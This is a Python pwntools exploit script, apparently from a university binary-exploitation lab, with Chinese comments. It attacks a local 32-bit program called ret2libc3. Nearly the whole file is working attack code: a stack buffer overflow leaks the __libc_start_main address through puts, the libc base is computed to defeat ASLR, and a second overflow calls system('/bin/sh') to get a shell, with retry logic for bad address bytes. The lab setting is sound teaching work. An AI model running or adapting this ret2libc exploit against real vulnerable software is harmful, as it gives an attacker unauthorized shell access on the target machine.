#!/usr/bin/env python3
# 实验 2A - ret2libc3 (缺 system, 也缺 "/bin/sh")
#
# 二进制里既没有 system 也没有 "/bin/sh", 只能用 libc 里的。但开了 ASLR, libc 基址每次都不一样,
# 所以要两次劫持控制流 (课件 p67/p68):
#   第 1 次: puts(got[__libc_start_main])  打印出 libc 里 __libc_start_main 的真实地址,
#           泄露完返回 _start, 程序从头再运行一遍 (main() 再提示输入一次)
#   第 2 次: 由泄露地址算出 libc 基址, 调用 libc 里的 system("/bin/sh")
#
# 用法: python3 exp.py            拿到交互式 shell
#       python3 exp.py id         非交互: 在拿到的 shell 里执行命令后退出 (./run.sh all 用它做自动验证)
import sys
from pwn import *

context(os='linux', arch='i386')

elf = ELF('./ret2libc3')
libc = elf.libc                              # 目标进程实际加载的 libc (本地即 /lib32/libc.so.6)

plt_puts = elf.plt['puts']
got_libc_start_main = elf.got['__libc_start_main']
addr_start = elf.symbols['_start']          # 泄露完返回 _start: 重新走一遍启动流程, main() 再运行一次 (会再提示输入), 栈布局与第一次完全相同

# 从 s 首地址到 main() 返回地址的距离 = ebp - s + 4, 由 tools/find_offset.py 量得
offset = 0x6c + 4

# Solution 1: 泄露 libc 地址
payload1 = flat([b'A' * offset, plt_puts, addr_start, got_libc_start_main])

sh = process('./ret2libc3')
for _ in range(16):
    # 随机出来的 libc 地址里偶尔会带 '\n' / '\x00' (概率约 2%): 泄露会被 puts 截断, 或者第 2 段 payload 被 gets 截断。
    # 遇到就换个进程重来 (ASLR 会给出新的 libc 基址)。
    sh.sendlineafter(b'Can you find it !?', payload1)
    leak = sh.recvuntil(b'\n', timeout=3)[:4]
    libc_start_main_addr = u32(leak) if len(leak) == 4 else 0
    libc_base = libc_start_main_addr - libc.symbols['__libc_start_main']
    system_addr = libc_base + libc.symbols['system']
    addr_bin_sh = libc_base + next(libc.search(b'/bin/sh'))
    ok = (libc_base & 0xfff == 0                      # libc 基址必然页对齐, 用它检查泄露是否正确
          and b'\n' not in p32(system_addr) + p32(addr_bin_sh))
    if ok:
        break
    sh.close()
    sh = process('./ret2libc3')
else:
    sys.exit('[!] 泄露 libc 基址失败')
log.success('libc_start_main = %#x -> libc base = %#x', libc_start_main_addr, libc_base)

# Solution 2: 用 libc 里的 system 和 "/bin/sh"
payload2 = b'A' * offset + p32(system_addr) + p32(0xdeadbeef) + p32(addr_bin_sh)

sh.sendlineafter(b'Can you find it !?', payload2)

if len(sys.argv) > 1:                       # 非交互: 拿到 shell 后执行给定命令后退出, 供 ./run.sh all 自动验证
    try:
        sh.recvrepeat(0.3)                   # 先等目标程序把第一行读走, 否则命令会被它提前读进自己的 stdio 缓冲区
        sh.sendline(' '.join(sys.argv[1:]).encode())
        print(sh.recvrepeat(1).decode(errors='replace'), end='')
    except (EOFError, OSError):             # 进程已经崩溃, 说明没有拿到 shell
        sys.exit('[!] exploit failed: process died')
    sh.close()
else:
    sh.interactive()
